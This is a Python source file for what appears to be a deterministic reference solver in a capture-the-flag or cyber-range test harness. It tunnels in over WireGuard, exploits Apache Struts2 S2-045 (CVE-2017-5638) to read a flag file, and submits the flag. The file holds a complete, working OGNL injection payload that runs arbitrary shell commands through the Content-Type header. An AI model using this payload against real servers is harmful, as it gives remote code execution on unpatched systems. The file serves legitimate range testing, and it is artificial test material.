"""Deterministic reference contestant for the L1 Struts2 S2-045 scenario.

This is fixed attack steps, not an API mock: it provisions the package through
the real contestant endpoints, brings up the real WireGuard tunnel, exploits
CVE-2017-5638 (S2-045) to read ``/flag``, and submits through the real submit
endpoint with an assignment-scoped credential. It is the deterministic stand-in
for ``e2e-allinone``; ``e2e-dsh`` never falls back to it.
"""

from __future__ import annotations

import http.client
import re
import subprocess
from pathlib import Path

from ..api import APIClient, HTTPTransport, cookie_opener
from ..package import prepare_package
from ..report import sanitize
from .base import SolveContext, SolveResult

# The command output is written straight to the response body by the OGNL
# expression; ``__CMD__`` is replaced at runtime, and ``.replace`` (not
# ``.format``) is used because the payload itself contains ``{``/``}`` map
# literals that must survive untouched.
S2_045_PAYLOAD = (
    "%{(#nike='multipart/form-data')."
    "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):"
    "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear())."
    "(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(#dm))))."
    "(#cmd='__CMD__')."
    "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
    "(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd}))."
    "(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true))."
    "(#process=#p.start())."
    "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
    "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
)

_FLAG = re.compile(r"\b[0-9a-fA-F]{64}\b")


def derive_target(wg_conf: str, *, port: int = 8080, host_offset: int = 10) -> tuple[str, int]:
    """Derive the L1 web node address from a wg0.conf AllowedIPs /24.

    The scenario's field.sysbox.hcl pins the web node to host offset 10 of the
    team's /24 subnet, so the target is ``<subnet-base>.10:<port>``.
    """
    for line in wg_conf.splitlines():
        stripped = line.strip()
        if not stripped.startswith("AllowedIPs"):
            continue
        for cidr in (c.strip() for c in stripped.split("=", 1)[1].split(",")):
            base, sep, suffix = cidr.partition("/")
            if sep and suffix == "24" and "." in base:
                octets = base.split(".")
                octets[-1] = str(host_offset)
                return ".".join(octets), port
    raise ValueError("wg0.conf has no /24 AllowedIPs to derive a target from")


class ReferenceContestant:
    def __init__(self, *, wg_timeout: float = 30.0) -> None:
        self.wg_timeout = wg_timeout

    def solve(self, context: SolveContext) -> SolveResult:
        try:
            prepared = prepare_package(context.endpoints, context.team_token, context.workspace)
            flag = self._exploit(prepared.wg_conf)
            status, score = self._submit(
                context.endpoints, prepared.agent_token, prepared.assignment_id, flag
            )
            return SolveResult(status=status, score=score)
        except Exception as exc:  # noqa: BLE001 - a solve failure is a result, not a crash
            message = str(exc)
            if message == "timed out":
                message = f"target timed out; wireguard diagnostics: {self._wireguard_diagnostics()}"
            return SolveResult(status="error", error=sanitize(message))

    def _exploit(self, wg_conf: Path) -> str:
        target, port = derive_target(wg_conf.read_text(encoding="utf-8"))
        up = subprocess.run(["wg-quick", "up", str(wg_conf)], check=False, capture_output=True, text=True)
        if up.returncode != 0:
            detail = (up.stderr or up.stdout or "wg-quick returned a non-zero status").strip()
            raise RuntimeError(f"wg-quick up failed: {sanitize(detail)}")
        try:
            return self._run_s2_045(target, port)
        finally:
            subprocess.run(
                ["wg-quick", "down", str(wg_conf)], check=False, capture_output=True, text=True
            )

    def _run_s2_045(self, host: str, port: int) -> str:
        payload = S2_045_PAYLOAD.replace("__CMD__", "cat /flag")
        conn = http.client.HTTPConnection(host, port, timeout=self.wg_timeout)
        try:
            conn.request("GET", "/", headers={"Content-Type": payload, "User-Agent": "cyberfield-e2e"})
            resp = conn.getresponse()
            body = resp.read().decode(errors="replace")
        except TimeoutError as exc:
            raise RuntimeError(f"target timed out; wireguard diagnostics: {self._wireguard_diagnostics()}") from exc
        finally:
            conn.close()
        match = _FLAG.search(body)
        if match is None:
            raise RuntimeError("S2-045 exploit returned no 64-hex flag")
        return match.group(0)

    @staticmethod
    def _wireguard_diagnostics() -> str:
        commands = (["wg", "show"], ["ip", "route", "show", "table", "51820"], ["ip", "rule", "show"])
        parts: list[str] = []
        for command in commands:
            result = subprocess.run(command, capture_output=True, text=True, check=False)
            parts.append(f"{' '.join(command)}={result.stdout.strip() or result.stderr.strip()}")
        return " | ".join(parts)

    def _submit(self, endpoints, agent_token: str, assignment_id: str, flag: str) -> tuple[str, int]:
        client = APIClient(endpoints.web, HTTPTransport(cookie_opener()))
        result = client.post_bearer(
            f"/v1/contestant/assignments/{assignment_id}/submit", {"flag": flag}, agent_token
        )
        return result.get("status", "unknown"), result.get("awarded_score", 0)
